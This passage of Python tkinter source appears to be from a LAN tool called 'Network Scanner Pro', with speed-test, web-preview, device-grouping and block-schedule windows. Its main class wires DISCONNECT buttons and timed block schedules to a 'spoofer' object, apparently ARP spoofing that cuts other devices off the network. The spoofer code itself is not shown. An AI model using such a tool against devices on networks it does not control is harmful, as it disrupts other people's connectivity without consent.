# ══════════════════════════════════════════════════════════════
# SPEED TEST WINDOW
# ══════════════════════════════════════════════════════════════
class SpeedTestWindow(tk.Toplevel):
    TEST_URLS = [
        ("Cloudflare 10MB",  "https://speed.cloudflare.com/__down?bytes=10000000"),
        ("Fast.com (Netflix)","https://api.fast.com/netflix/speedtest/v2?https=true&token=YXNkZmFzZGxmbnNkYWZoYXNkZmhrYWxm"),
    ]
    FALLBACK_URLS = [
        "http://proof.ovh.net/files/10Mb.dat",
        "http://speedtest.ftp.otenet.gr/files/test10Mb.db",
    ]

    def __init__(self, parent, th):
        super().__init__(parent)
        self.title("📊 Internet Speed Test")
        self.geometry("500x520")
        self.configure(bg=th["bg"])
        self.th = th
        self.testing = False
        self._build()

    def _build(self):
        th = self.th
        tk.Label(self, text="📊  INTERNET SPEED TEST", font=("Segoe UI", 15, "bold"),
                 bg=th["bg"], fg=th["accent"]).pack(pady=(18, 4))
        tk.Label(self, text="Tests download speed via your internet connection",
                 font=("Segoe UI", 9), bg=th["bg"], fg=th["fg2"]).pack()

        # Big speed display
        disp = tk.Frame(self, bg=th["bg2"], pady=20)
        disp.pack(fill=tk.X, padx=30, pady=20)
        self.speed_lbl = tk.Label(disp, text="—", font=("Consolas", 52, "bold"),
                                   bg=th["bg2"], fg=th["accent"])
        self.speed_lbl.pack()
        tk.Label(disp, text="Mbps", font=("Segoe UI", 14),
                 bg=th["bg2"], fg=th["fg2"]).pack()

        # Progress bar
        self.pb_var = tk.DoubleVar(value=0)
        self.pb = ttk.Progressbar(self, variable=self.pb_var, maximum=100,
                                   mode="determinate", length=440)
        self.pb.pack(pady=8)

        self.status_lbl = tk.Label(self, text="Ready to test", font=("Segoe UI", 10),
                                    bg=th["bg"], fg=th["fg2"])
        self.status_lbl.pack()

        self.start_btn = tk.Button(self, text="▶  Start Speed Test",
                                    font=("Segoe UI", 12, "bold"),
                                    bg=th["green"], fg="white", relief=tk.FLAT,
                                    width=20, command=self._start)
        self.start_btn.pack(pady=16)

        # Results log
        f = tk.Frame(self, bg=th["bg2"])
        f.pack(fill=tk.BOTH, expand=True, padx=20, pady=(0, 12))
        self.log_box = scrolledtext.ScrolledText(f, font=("Consolas", 9),
                                                  bg=th["bg"], fg=th["fg2"],
                                                  height=8, relief=tk.FLAT)
        self.log_box.pack(fill=tk.BOTH, expand=True)

    def _log(self, msg, color=None):
        self.log_box.insert(tk.END, f"[{datetime.now().strftime('%H:%M:%S')}] {msg}\n")
        self.log_box.see(tk.END)

    def _start(self):
        if self.testing:
            return
        self.testing = True
        self.start_btn.config(state=tk.DISABLED, text="⏳ Testing...")
        self.speed_lbl.config(text="...")
        self.pb_var.set(0)
        threading.Thread(target=self._run_test, daemon=True).start()

    def _run_test(self):
        self.after(0, lambda: self._log("🚀 Starting download speed test..."))
        speeds = []
        urls = [u for _, u in self.TEST_URLS] + self.FALLBACK_URLS
        tested = 0
        for url in urls:
            if tested >= 2:
                break
            try:
                self.after(0, lambda u=url: self._log(f"📡 Connecting to {u[:50]}..."))
                self.after(0, lambda: self.status_lbl.config(text="Downloading..."))
                start = time.time()
                total_bytes = 0
                req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
                with urllib.request.urlopen(req, timeout=10) as resp:
                    chunk_size = 65536
                    max_time = 8
                    while time.time() - start < max_time:
                        chunk = resp.read(chunk_size)
                        if not chunk:
                            break
                        total_bytes += len(chunk)
                        elapsed = time.time() - start
                        if elapsed > 0:
                            mbps = (total_bytes * 8) / (elapsed * 1_000_000)
                            self.after(0, lambda s=mbps: self.speed_lbl.config(text=f"{s:.1f}"))
                            prog = min(100, (elapsed / max_time) * 100)
                            self.after(0, lambda p=prog: self.pb_var.set(p))

                elapsed = time.time() - start
                if total_bytes > 100_000 and elapsed > 0:
                    mbps = (total_bytes * 8) / (elapsed * 1_000_000)
                    speeds.append(mbps)
                    mb = total_bytes / 1_000_000
                    self.after(0, lambda s=mbps, b=mb, e=elapsed:
                               self._log(f"✅ {s:.2f} Mbps  ({b:.1f} MB in {e:.1f}s)"))
                    tested += 1
            except Exception as e:
                self.after(0, lambda err=e: self._log(f"⚠️  {err}"))

        if speeds:
            avg = sum(speeds) / len(speeds)
            self.after(0, lambda: self.speed_lbl.config(text=f"{avg:.1f}"))
            self.after(0, lambda: self.pb_var.set(100))
            qual = ("🚀 Excellent" if avg > 50 else "✅ Good" if avg > 20
                    else "⚡ Fair" if avg > 5 else "🐢 Slow")
            self.after(0, lambda: self.status_lbl.config(
                text=f"{qual} — Avg: {avg:.1f} Mbps"))
            self.after(0, lambda: self._log(f"📊 Average speed: {avg:.2f} Mbps  {qual}"))
        else:
            self.after(0, lambda: self.speed_lbl.config(text="Error"))
            self.after(0, lambda: self.status_lbl.config(text="❌ Test failed — check internet"))
            self.after(0, lambda: self._log("❌ Could not complete speed test"))

        self.testing = False
        self.after(0, lambda: self.start_btn.config(state=tk.NORMAL, text="▶  Start Speed Test"))


# ══════════════════════════════════════════════════════════════
# BLOCK SCHEDULE WINDOW
# ══════════════════════════════════════════════════════════════
class BlockScheduleWindow(tk.Toplevel):
    DAYS = ["Mon", "Tue", "Wed", "Thu", "Fri", "Sat", "Sun"]

    def __init__(self, parent, devices, names, schedule_mgr, th, apply_cb):
        super().__init__(parent)
        self.title("📅 Block Schedules")
        self.geometry("700x580")
        self.configure(bg=th["bg"])
        self.th = th
        self.schedule_mgr = schedule_mgr
        self.apply_cb = apply_cb
        self.devices = devices
        self.names = names
        self._build()
        self._refresh_list()

    def _build(self):
        th = self.th
        tk.Label(self, text="📅  BLOCK SCHEDULES", font=("Segoe UI", 15, "bold"),
                 bg=th["bg"], fg=th["accent"]).pack(pady=(14, 2))
        tk.Label(self, text="Automatically block devices at specified times",
                 font=("Segoe UI", 9), bg=th["bg"], fg=th["fg2"]).pack()

        # Schedule list
        lf = tk.Frame(self, bg=th["bg2"])
        lf.pack(fill=tk.BOTH, expand=True, padx=14, pady=10)

        style = ttk.Style()
        style.configure("S.Treeview", background=th["bg"], foreground=th["fg"],
                        fieldbackground=th["bg"], font=("Consolas", 9), rowheight=26)
        style.configure("S.Treeview.Heading", background=th["bg3"],
                        foreground=th["accent"], font=("Segoe UI", 9, "bold"))

        cols = ("Device", "IP", "Block Time", "Days", "Status")
        self.sched_tree = ttk.Treeview(lf, columns=cols, show="headings", style="S.Treeview")
        for col, w in [("Device", 130), ("IP", 115), ("Block Time", 130), ("Days", 155), ("Status", 80)]:
            self.sched_tree.heading(col, text=col)
            self.sched_tree.column(col, width=w)
        sb = ttk.Scrollbar(lf, orient=tk.VERTICAL, command=self.sched_tree.yview)
        self.sched_tree.configure(yscrollcommand=sb.set)
        self.sched_tree.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)
        sb.pack(side=tk.RIGHT, fill=tk.Y)

        bf = tk.Frame(self, bg=th["bg"])
        bf.pack(fill=tk.X, padx=14, pady=4)
        tk.Button(bf, text="➕ Add Schedule", font=("Segoe UI", 10, "bold"),
                  bg=th["green"], fg="white", relief=tk.FLAT,
                  command=self._add_dialog).pack(side=tk.LEFT, padx=4)
        tk.Button(bf, text="🗑 Remove", font=("Segoe UI", 10),
                  bg=th["red"], fg="white", relief=tk.FLAT,
                  command=self._remove).pack(side=tk.LEFT, padx=4)
        tk.Button(bf, text="✅ Apply Now", font=("Segoe UI", 10),
                  bg=th["accent"], fg="white", relief=tk.FLAT,
                  command=self.apply_cb).pack(side=tk.RIGHT, padx=4)

        self.now_lbl = tk.Label(self, text="", font=("Segoe UI", 9),
                                 bg=th["bg"], fg=th["fg2"])
        self.now_lbl.pack(pady=4)
        self._tick()

    def _tick(self):
        self.now_lbl.config(text=f"Current time: {datetime.now().strftime('%A  %H:%M:%S')}")
        self.after(1000, self._tick)

    def _refresh_list(self):
        for item in self.sched_tree.get_children():
            self.sched_tree.delete(item)
        for s in self.schedule_mgr.get_all():
            name = self.names.get(s.get("mac", "")) or s.get("name", "-")
            days = ", ".join(self.DAYS[d] for d in s.get("days", list(range(7))))
            status = "✅ ON" if s.get("enabled") else "⏸ OFF"
            self.sched_tree.insert("", tk.END, values=(
                name, s.get("ip", "-"),
                f"{s['start']} → {s['end']}",
                days, status
            ))

    def _remove(self):
        sel = self.sched_tree.selection()
        if not sel:
            messagebox.showwarning("", "Select a schedule to delete!", parent=self)
            return
        vals = self.sched_tree.item(sel[0])['values']
        ip = vals[1]
        device_name = vals[0]

        # schedule_mgr.schedules key = MAC.upper()
        # Find the key directly by matching IP
        mac_to_remove = None
        for key, s in self.schedule_mgr.schedules.items():
            if s.get("ip") == ip:
                mac_to_remove = key
                break

        # Fallback: search devices dict
        if not mac_to_remove:
            for d in self.devices.values():
                if d.get("ip") == ip:
                    mac_to_remove = d.get("mac", "").upper()
                    break

        if not mac_to_remove:
            mac_to_remove = ip

        confirm = messagebox.askyesno(
            "Delete Schedule",
            f"Delete schedule for:\n{device_name} ({ip})?",
            parent=self
        )
        if not confirm:
            return

        self.schedule_mgr.remove(mac_to_remove)
        self._refresh_list()
        messagebox.showinfo("Deleted", f"Schedule deleted for {device_name}", parent=self)

    def _add_dialog(self):
        th = self.th
        dlg = tk.Toplevel(self)
        dlg.title("➕ Add Schedule")
        dlg.geometry("470x500")
        dlg.configure(bg=th["bg"])
        dlg.transient(self)
        dlg.grab_set()

        tk.Label(dlg, text="➕  NEW BLOCK SCHEDULE", font=("Segoe UI", 13, "bold"),
                 bg=th["bg"], fg=th["accent"]).pack(pady=(14, 8))

        # ── Device selector ──
        df = tk.Frame(dlg, bg=th["bg"])
        df.pack(fill=tk.X, padx=20, pady=4)
        tk.Label(df, text="Device:", font=("Segoe UI", 10), bg=th["bg"], fg=th["fg"]).pack(anchor="w")

        # Build device list: store as list of (label, ip, mac)
        dev_list = []
        for ip, d in self.devices.items():
            mac = d.get("mac", "-")
            custom = self.names.get(mac)           # DeviceNames.get(mac) — no default needed
            label_name = custom or d.get("vendor", "") or ip
            dev_list.append((f"{label_name}  ({ip})", ip, mac))

        if not dev_list:
            messagebox.showwarning("No Devices", "No devices found!\nPlease run a scan first.", parent=dlg)
            dlg.destroy()
            return

        dev_labels = [x[0] for x in dev_list]
        dev_var = tk.StringVar(value=dev_labels[0])
        ttk.Combobox(df, textvariable=dev_var, values=dev_labels,
                     state="readonly", font=("Segoe UI", 10), width=40).pack(fill=tk.X, ipady=3)

        # ── Time pickers ──
        tf = tk.Frame(dlg, bg=th["bg"])
        tf.pack(fill=tk.X, padx=20, pady=10)

        tk.Label(tf, text="Block From:", font=("Segoe UI", 10), bg=th["bg"], fg=th["fg"]).grid(row=0, column=0, sticky="w", pady=4)
        sh_var = tk.StringVar(value="22")
        sm_var = tk.StringVar(value="00")
        tk.Spinbox(tf, from_=0, to=23, textvariable=sh_var, width=4, format="%02.0f",
                   font=("Segoe UI", 11)).grid(row=0, column=1, padx=4)
        tk.Label(tf, text=":", font=("Segoe UI", 12, "bold"), bg=th["bg"], fg=th["fg"]).grid(row=0, column=2)
        tk.Spinbox(tf, from_=0, to=59, textvariable=sm_var, width=4, format="%02.0f",
                   font=("Segoe UI", 11)).grid(row=0, column=3, padx=4)
        tk.Label(tf, text="(24hr)", font=("Segoe UI", 8), bg=th["bg"], fg=th["fg2"]).grid(row=0, column=4, padx=6)

        tk.Label(tf, text="Block Until:", font=("Segoe UI", 10), bg=th["bg"], fg=th["fg"]).grid(row=1, column=0, sticky="w", pady=4)
        eh_var = tk.StringVar(value="06")
        em_var = tk.StringVar(value="00")
        tk.Spinbox(tf, from_=0, to=23, textvariable=eh_var, width=4, format="%02.0f",
                   font=("Segoe UI", 11)).grid(row=1, column=1, padx=4)
        tk.Label(tf, text=":", font=("Segoe UI", 12, "bold"), bg=th["bg"], fg=th["fg"]).grid(row=1, column=2)
        tk.Spinbox(tf, from_=0, to=59, textvariable=em_var, width=4, format="%02.0f",
                   font=("Segoe UI", 11)).grid(row=1, column=3, padx=4)
        tk.Label(tf, text="(overnight OK)", font=("Segoe UI", 8), bg=th["bg"], fg=th["fg2"]).grid(row=1, column=4, padx=6)

        # ── Days ──
        tk.Label(dlg, text="Active Days:", font=("Segoe UI", 10), bg=th["bg"], fg=th["fg"]).pack(anchor="w", padx=20, pady=(4,0))
        day_frame = tk.Frame(dlg, bg=th["bg"])
        day_frame.pack(padx=20, pady=6)
        day_vars = []
        for idx, day in enumerate(self.DAYS):
            bv = tk.BooleanVar(value=True)
            day_vars.append(bv)
            tk.Checkbutton(day_frame, text=day, variable=bv,
                           font=("Segoe UI", 9), bg=th["bg"], fg=th["fg"],
                           selectcolor=th["bg3"], activebackground=th["bg"]).grid(row=0, column=idx, padx=5)

        # quick-select buttons
        qf = tk.Frame(dlg, bg=th["bg"]); qf.pack()
        def _set_days(which):
            for i, bv in enumerate(day_vars):
                bv.set(i < 5 if which == "week" else i >= 5 if which == "weekend" else True)
        tk.Button(qf, text="Weekdays", font=("Segoe UI", 8), bg=th["bg3"], fg=th["fg"],
                  relief=tk.FLAT, command=lambda: _set_days("week")).pack(side=tk.LEFT, padx=4)
        tk.Button(qf, text="Weekend", font=("Segoe UI", 8), bg=th["bg3"], fg=th["fg"],
                  relief=tk.FLAT, command=lambda: _set_days("weekend")).pack(side=tk.LEFT, padx=4)
        tk.Button(qf, text="All", font=("Segoe UI", 8), bg=th["bg3"], fg=th["fg"],
                  relief=tk.FLAT, command=lambda: _set_days("all")).pack(side=tk.LEFT, padx=4)

        err_lbl = tk.Label(dlg, text="", font=("Segoe UI", 9), bg=th["bg"], fg=th["red"])
        err_lbl.pack(pady=2)

        def _save():
            # Get selected device
            sel_label = dev_var.get()
            sel_item = next((x for x in dev_list if x[0] == sel_label), None)
            if not sel_item:
                err_lbl.config(text="❌ Select a valid device!"); return
            _, ip, mac = sel_item

            # Parse times safely
            try:
                sh = int(sh_var.get()); sm = int(sm_var.get())
                eh = int(eh_var.get()); em = int(em_var.get())
            except ValueError:
                err_lbl.config(text="❌ Invalid time value!"); return

            # Get selected days
            days = [i for i, bv in enumerate(day_vars) if bv.get()]
            if not days:
                err_lbl.config(text="❌ Select at least one day!"); return

            # Get display name
            name = self.names.get(mac) or self.devices.get(ip, {}).get("vendor", ip)

            # Save
            self.schedule_mgr.set_schedule(mac, ip, name, sh, sm, eh, em, days)
            self._refresh_list()
            dlg.destroy()
            messagebox.showinfo("Saved", f"✅ Schedule saved!\n{name} ({ip})\n{sh:02d}:{sm:02d} → {eh:02d}:{em:02d}", parent=self)

        tk.Button(dlg, text="💾 Save Schedule", font=("Segoe UI", 11, "bold"),
                  bg=th["green"], fg="white", relief=tk.FLAT, width=18,
                  command=_save).pack(pady=12)


# ══════════════════════════════════════════════════════════════
# DEVICE CHAT WINDOW
# ══════════════════════════════════════════════════════════════



# ══════════════════════════════════════════════════════════════
# WEB PREVIEW WINDOW (Screenshot alternative)
# ══════════════════════════════════════════════════════════════
class WebPreviewWindow(tk.Toplevel):
    def __init__(self, parent, ip, name, th):
        super().__init__(parent)
        self.title(f"📸 Web Preview — {name or ip}")
        self.geometry("720x580")
        self.configure(bg=th["bg"])
        self.ip = ip
        self.th = th
        self._build(name)
        self.after(200, self._load)

    def _build(self, name):
        th = self.th
        tk.Label(self, text="📸  WEB PREVIEW", font=("Segoe UI", 15, "bold"),
                 bg=th["bg"], fg=th["accent"]).pack(pady=(14, 2))

        uf = tk.Frame(self, bg=th["bg"])
        uf.pack(fill=tk.X, padx=14, pady=6)
        self.url_var = tk.StringVar(value=f"http://{self.ip}")
        tk.Label(uf, text="URL:", font=("Segoe UI", 10), bg=th["bg"], fg=th["fg"]).pack(side=tk.LEFT)
        self.url_entry = tk.Entry(uf, textvariable=self.url_var, font=("Consolas", 11),
                                   bg=th["bg2"], fg=th["fg"], insertbackground=th["accent"],
                                   relief=tk.FLAT, bd=3, width=40)
        self.url_entry.pack(side=tk.LEFT, padx=6, ipady=4, fill=tk.X, expand=True)
        self.url_entry.bind("<Return>", lambda e: self._load())
        for proto in ["http://", "https://"]:
            tk.Button(uf, text=proto.replace("://", ""), font=("Segoe UI", 8),
                      bg=th["bg3"], fg=th["fg"], relief=tk.FLAT,
                      command=lambda p=proto: (self.url_var.set(p + self.ip), self._load())).pack(side=tk.LEFT, padx=2)

        self.status_lbl = tk.Label(self, text="Loading...", font=("Segoe UI", 9),
                                    bg=th["bg"], fg=th["fg2"])
        self.status_lbl.pack()

        # Tabs
        nb = ttk.Notebook(self)
        nb.pack(fill=tk.BOTH, expand=True, padx=12, pady=6)

        # Tab: Rendered Info
        t1 = tk.Frame(nb, bg=th["bg"]); nb.add(t1, text="📄 Page Info")
        self.info_text = scrolledtext.ScrolledText(t1, font=("Segoe UI", 10),
                                                    bg=th["bg"], fg=th["fg"],
                                                    relief=tk.FLAT, wrap=tk.WORD)
        self.info_text.pack(fill=tk.BOTH, expand=True)
        self.info_text.tag_configure("h1",       foreground=th["accent"], font=("Segoe UI", 13, "bold"))
        self.info_text.tag_configure("h2",       foreground=th["accent"], font=("Segoe UI", 11, "bold"))
        self.info_text.tag_configure("label",    foreground=th["fg2"])
        self.info_text.tag_configure("value",    foreground=th["green"])
        self.info_text.tag_configure("link",     foreground=th["yellow"])
        self.info_text.tag_configure("error",    foreground=th["red"])

        # Tab: Raw HTML
        t2 = tk.Frame(nb, bg=th["bg"]); nb.add(t2, text="🗒 Raw HTML")
        self.html_text = scrolledtext.ScrolledText(t2, font=("Consolas", 8),
                                                    bg=th["bg"], fg=th["fg2"],
                                                    relief=tk.FLAT)
        self.html_text.pack(fill=tk.BOTH, expand=True)

        bf = tk.Frame(self, bg=th["bg"])
        bf.pack(fill=tk.X, padx=14, pady=6)
        tk.Button(bf, text="🔄 Refresh", font=("Segoe UI", 9, "bold"),
                  bg=th["green"], fg="white", relief=tk.FLAT,
                  command=self._load).pack(side=tk.LEFT, padx=4)
        tk.Button(bf, text="🌐 Open in Browser", font=("Segoe UI", 9),
                  bg=th["bg3"], fg=th["fg"], relief=tk.FLAT,
                  command=lambda: webbrowser.open(self.url_var.get())).pack(side=tk.LEFT, padx=4)

    def _load(self):
        url = self.url_var.get().strip()
        if not url.startswith("http"):
            url = "http://" + url
            self.url_var.set(url)
        self.status_lbl.config(text=f"Loading {url}...")
        threading.Thread(target=self._fetch, args=(url,), daemon=True).start()

    def _fetch(self, url):
        try:
            req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=8) as resp:
                raw = resp.read(80000)
                headers = dict(resp.headers)
                code = resp.getcode()
                final_url = resp.geturl()

            try:
                html = raw.decode("utf-8", "ignore")
            except:
                html = raw.decode("latin-1", "ignore")

            # Extract info
            title_m = re.search(r"<title[^>]*>(.*?)</title>", html, re.I | re.S)
            title = title_m.group(1).strip()[:100] if title_m else "(No title)"
            desc_m = re.search(r'<meta[^>]*name=["\']description["\'][^>]*content=["\'](.*?)["\']', html, re.I)
            desc = desc_m.group(1)[:200] if desc_m else ""
            links = re.findall(r'href=["\']([^"\']+)["\']', html)[:20]
            forms = re.findall(r'<form[^>]*action=["\']([^"\']*)["\']', html, re.I)
            imgs = len(re.findall(r'<img', html, re.I))
            scripts = len(re.findall(r'<script', html, re.I))
            server = headers.get("Server", "Unknown")
            ct = headers.get("Content-Type", "Unknown")

            self.after(0, lambda: self._show_info(code, final_url, title, desc, links, forms,
                                                   imgs, scripts, server, ct, html))
        except urllib.error.URLError as e:
            self.after(0, lambda: self._show_error(f"Connection failed: {e.reason}"))
        except Exception as e:
            self.after(0, lambda: self._show_error(str(e)))

    def _show_info(self, code, url, title, desc, links, forms, imgs, scripts, server, ct, html):
        self.status_lbl.config(text=f"✅ HTTP {code} — {len(html)} bytes")
        it = self.info_text
        it.config(state=tk.NORMAL); it.delete(1.0, tk.END)
        it.insert(tk.END, f"{title}\n", "h1")
        it.insert(tk.END, f"{'─'*60}\n\n")
        for lbl, val in [("URL", url), ("HTTP Status", str(code)), ("Server", server),
                          ("Content-Type", ct), ("Page Size", f"{len(html):,} bytes"),
                          ("Images", str(imgs)), ("Scripts", str(scripts))]:
            it.insert(tk.END, f"  {lbl:<16}", "label")
            it.insert(tk.END, f"{val}\n", "value")
        if desc:
            it.insert(tk.END, f"\n  Description:\n  {desc}\n", "label")
        if forms:
            it.insert(tk.END, f"\n📝 Forms ({len(forms)}):\n", "h2")
            for f in forms:
                it.insert(tk.END, f"  {f}\n", "link")
        if links:
            it.insert(tk.END, f"\n🔗 Links found ({len(links)}):\n", "h2")
            for l in links[:15]:
                it.insert(tk.END, f"  {l}\n", "link")
        it.config(state=tk.DISABLED)
        self.html_text.delete(1.0, tk.END)
        self.html_text.insert(tk.END, html[:50000])

    def _show_error(self, msg):
        self.status_lbl.config(text=f"❌ Error")
        self.info_text.config(state=tk.NORMAL); self.info_text.delete(1.0, tk.END)
        self.info_text.insert(tk.END, f"❌  Cannot connect\n\n{msg}\n", "error")
        self.info_text.insert(tk.END, "\nThis device may not have a web interface.\nTry port 8080 or 8443.", "label")
        self.info_text.config(state=tk.DISABLED)


# ══════════════════════════════════════════════════════════════
# DEVICE GROUPING DIALOG
# ══════════════════════════════════════════════════════════════
class GroupDialog(tk.Toplevel):
    def __init__(self, parent, ip, mac, name, current_group, group_mgr, th, callback):
        super().__init__(parent)
        self.title("🧠 Assign Group")
        self.geometry("340x310")
        self.configure(bg=th["bg"])
        self.resizable(False, False)
        self.transient(parent)
        self.grab_set()
        self.group_mgr = group_mgr
        self.mac = mac
        self.callback = callback

        tk.Label(self, text="🧠  DEVICE GROUP", font=("Segoe UI", 13, "bold"),
                 bg=th["bg"], fg=th["accent"]).pack(pady=(16, 4))
        tk.Label(self, text=f"{name or ip}  |  {mac}",
                 font=("Consolas", 9), bg=th["bg"], fg=th["fg2"]).pack()

        tk.Frame(self, bg=th["border"], height=1).pack(fill=tk.X, padx=20, pady=12)

        self.sel = tk.StringVar(value=current_group)
        for g in GroupManager.GROUPS:
            color = GroupManager.COLORS.get(g, "#424949")
            rb = tk.Radiobutton(self, text=f"  {g}", variable=self.sel, value=g,
                                 font=("Segoe UI", 11), bg=th["bg"], fg=color,
                                 selectcolor=th["bg3"], activebackground=th["bg"],
                                 indicatoron=1)
            rb.pack(anchor="w", padx=40, pady=2)

        bf = tk.Frame(self, bg=th["bg"])
        bf.pack(pady=14)
        tk.Button(bf, text="💾 Save", font=("Segoe UI", 11, "bold"),
                  bg=th["green"], fg="white", relief=tk.FLAT, width=10,
                  command=self._save).pack(side=tk.LEFT, padx=6)
        tk.Button(bf, text="Cancel", font=("Segoe UI", 10),
                  bg=th["bg3"], fg=th["fg"], relief=tk.FLAT, width=8,
                  command=self.destroy).pack(side=tk.LEFT, padx=4)

    def _save(self):
        self.group_mgr.set(self.mac, self.sel.get())
        self.callback(self.mac, self.sel.get())
        self.destroy()



# ══════════════════════════════════════════════════════════════
# MAIN APP
# ══════════════════════════════════════════════════════════════
class NetworkScanner:
    def __init__(self, root):
        self.root=root
        self.root.title("🌐 Network Scanner Pro")
        self.root.geometry("1450x900")

        self.theme_name="dark"
        self.th=THEMES["dark"]

        self.devices={}
        self.router_ip=None; self.router_mac=None
        self.my_ip=None; self.my_mac=None; self.network=None; self.active_iface=None
        self.scanning=False; self.spoofer=None
        self.device_names=DeviceNames()
        self.device_history=DeviceHistory()
        self.group_mgr=GroupManager()
        self.schedule_mgr=ScheduleManager()
        self.known_macs=set()

        # Auto-scan
        self.autoscan_var=tk.BooleanVar(value=False)
        self.autoscan_interval=tk.IntVar(value=5)
        self._autoscan_job=None

        # Search filter
        self.search_var=tk.StringVar()
        self.search_var.trace("w", lambda *a: self._apply_filter())

        self.setup_ui()
        self.run_diagnostics()
        self._schedule_refresh()
        self._schedule_check_loop()

    # ── Theme ────────────────────────────────────────────────
    def toggle_theme(self):
        self.theme_name="light" if self.theme_name=="dark" else "dark"
        self.th=THEMES[self.theme_name]
        self.theme_btn.config(text="☀️ Light" if self.theme_name=="dark" else "🌙 Dark")
        self.log(f"🎨 Theme: {self.theme_name.upper()}", "info")
        messagebox.showinfo("Theme", f"Theme changed to {self.theme_name.title()}!\nRestart app to apply fully.")

    # ── Refresh countdown ─────────────────────────────────────
    def _schedule_refresh(self):
        self._do_refresh(); self.root.after(30000, self._schedule_refresh)

    def _do_refresh(self):
        if not self.spoofer: return
        for item in self.tree.get_children():
            vals=list(self.tree.item(item)['values'])
            ip=vals[3]  # Status|Ping|Name|IP|MAC|Vendor|Hostname
            if self.spoofer.is_atk(ip):
                eta=self.spoofer.eta(ip)
                if eta is not None:
                    h,m=int(eta//3600),int((eta%3600)//60)
                    vals[0]=f"⛔ {h}h{m:02d}m"
                else: vals[0]="⛔ BLOCKED"
                self.tree.item(item,values=vals)

    # ── UI BUILD ─────────────────────────────────────────────
    def setup_ui(self):
        th=self.th
        self.root.configure(bg=th["bg"])

        # ─ Header ─
        hdr=tk.Frame(self.root,bg=th["bg2"])
        hdr.pack(fill=tk.X,padx=10,pady=8)
        left_hdr=tk.Frame(hdr,bg=th["bg2"]); left_hdr.pack(side=tk.LEFT,fill=tk.Y)
        tk.Label(left_hdr,text="🌐 NETWORK SCANNER PRO",font=("Segoe UI",22,"bold"),bg=th["bg2"],fg=th["accent"]).pack(side=tk.LEFT,padx=15,pady=8)
        tk.Label(left_hdr,text="v2.0",font=("Segoe UI",10),bg=th["bg2"],fg=th["fg2"]).pack(side=tk.LEFT,pady=8)
        right_hdr=tk.Frame(hdr,bg=th["bg2"]); right_hdr.pack(side=tk.RIGHT,padx=10)
        self.theme_btn=tk.Button(right_hdr,text="☀️ Light",font=("Segoe UI",9),bg=th["bg3"],fg=th["fg"],relief=tk.FLAT,padx=10,command=self.toggle_theme)
        self.theme_btn.pack(side=tk.RIGHT,pady=8,padx=4)
        self.status_label=tk.Label(right_hdr,text="Initializing...",font=("Consolas",9),bg=th["bg2"],fg=th["fg2"])
        self.status_label.pack(side=tk.RIGHT,padx=10,pady=8)

        if not is_admin():
            warn=tk.Frame(self.root,bg=th["red"])
            warn.pack(fill=tk.X,padx=10)
            tk.Label(warn,text="⚠️ NOT RUNNING AS ADMINISTRATOR — Run as Admin for full features!",
                     font=("Segoe UI",10,"bold"),bg=th["red"],fg="white").pack(pady=4)

        # ─ Toolbar row 1 ─
        ctrl=tk.Frame(self.root,bg=th["bg2"]); ctrl.pack(fill=tk.X,padx=10,pady=4)
        r1=tk.Frame(ctrl,bg=th["bg2"]); r1.pack(fill=tk.X,padx=8,pady=4)

        tk.Label(r1,text="Network:",font=("Segoe UI",10),bg=th["bg2"],fg=th["accent"]).pack(side=tk.LEFT)
        self.network_entry=tk.Entry(r1,font=("Consolas",11),bg=th["bg"],fg=th["fg"],insertbackground=th["accent"],relief=tk.FLAT,bd=3,width=18)
        self.network_entry.pack(side=tk.LEFT,padx=5,ipady=4)
        self.scan_btn=tk.Button(r1,text="🔍 SCAN ALL",font=("Segoe UI",11,"bold"),bg=th["green"],fg="white",relief=tk.FLAT,width=14,command=self.start_full_scan,cursor="hand2")
        self.scan_btn.pack(side=tk.LEFT,padx=6)
        tk.Button(r1,text="⛔ DISCONNECT",font=("Segoe UI",10,"bold"),bg=th["red"],fg="white",relief=tk.FLAT,width=13,command=self.disconnect_selected).pack(side=tk.LEFT,padx=4)
        tk.Button(r1,text="✅ RECONNECT",font=("Segoe UI",10,"bold"),bg=th["green"],fg="white",relief=tk.FLAT,width=12,command=self.reconnect_selected).pack(side=tk.LEFT,padx=4)
        tk.Button(r1,text="🔄 ALL",font=("Segoe UI",9),bg=th["sel"],fg="white",relief=tk.FLAT,command=self.reconnect_all).pack(side=tk.LEFT,padx=4)

        # Export + Map + History buttons
        for txt,cmd,fg in [("📤 Export CSV",self.export_csv,th["orange"]),("🗺️ Map",self.show_map,th["accent"]),("📂 History",self.show_history,th["yellow"]),("📅 Schedule",self.show_schedule,th["red"]),("📊 Speed",self.speed_test,th["accent"])]:
            tk.Button(r1,text=txt,font=("Segoe UI",9),bg=th["bg3"],fg=fg,relief=tk.FLAT,command=cmd).pack(side=tk.RIGHT,padx=3)

        # ─ Toolbar row 2 ─
        r2=tk.Frame(ctrl,bg=th["bg2"]); r2.pack(fill=tk.X,padx=8,pady=4)
        tk.Label(r2,text="Quick:",font=("Segoe UI",9),bg=th["bg2"],fg=th["fg2"]).pack(side=tk.LEFT)
        for lbl,mth in [("Ping","ping"),("ARP Cache","cache"),("ARP Scan","arp"),("TCP","tcp")]:
            tk.Button(r2,text=lbl,font=("Segoe UI",9),bg=th["bg3"],fg=th["fg"],relief=tk.FLAT,command=lambda m=mth:self.start_scan(m)).pack(side=tk.LEFT,padx=3)

        tk.Label(r2,text="  🔍",font=("Segoe UI",10),bg=th["bg2"],fg=th["fg2"]).pack(side=tk.LEFT,padx=(15,2))
        self.search_entry=tk.Entry(r2,textvariable=self.search_var,font=("Segoe UI",10),bg=th["bg"],fg=th["fg"],insertbackground=th["accent"],relief=tk.FLAT,bd=3,width=22)
        self.search_entry.pack(side=tk.LEFT,ipady=3)
        tk.Label(r2,text="Search IP/Name/Vendor",font=("Segoe UI",8),bg=th["bg2"],fg=th["fg2"]).pack(side=tk.LEFT,padx=4)

        # Auto-scan controls
        tk.Label(r2,text="  ⏱ Auto-Scan:",font=("Segoe UI",9),bg=th["bg2"],fg=th["fg2"]).pack(side=tk.LEFT,padx=(20,4))
        self.autoscan_cb=tk.Checkbutton(r2,variable=self.autoscan_var,bg=th["bg2"],fg=th["fg"],selectcolor=th["bg3"],command=self._toggle_autoscan)
        self.autoscan_cb.pack(side=tk.LEFT)
        tk.Label(r2,text="Every",font=("Segoe UI",9),bg=th["bg2"],fg=th["fg2"]).pack(side=tk.LEFT,padx=2)
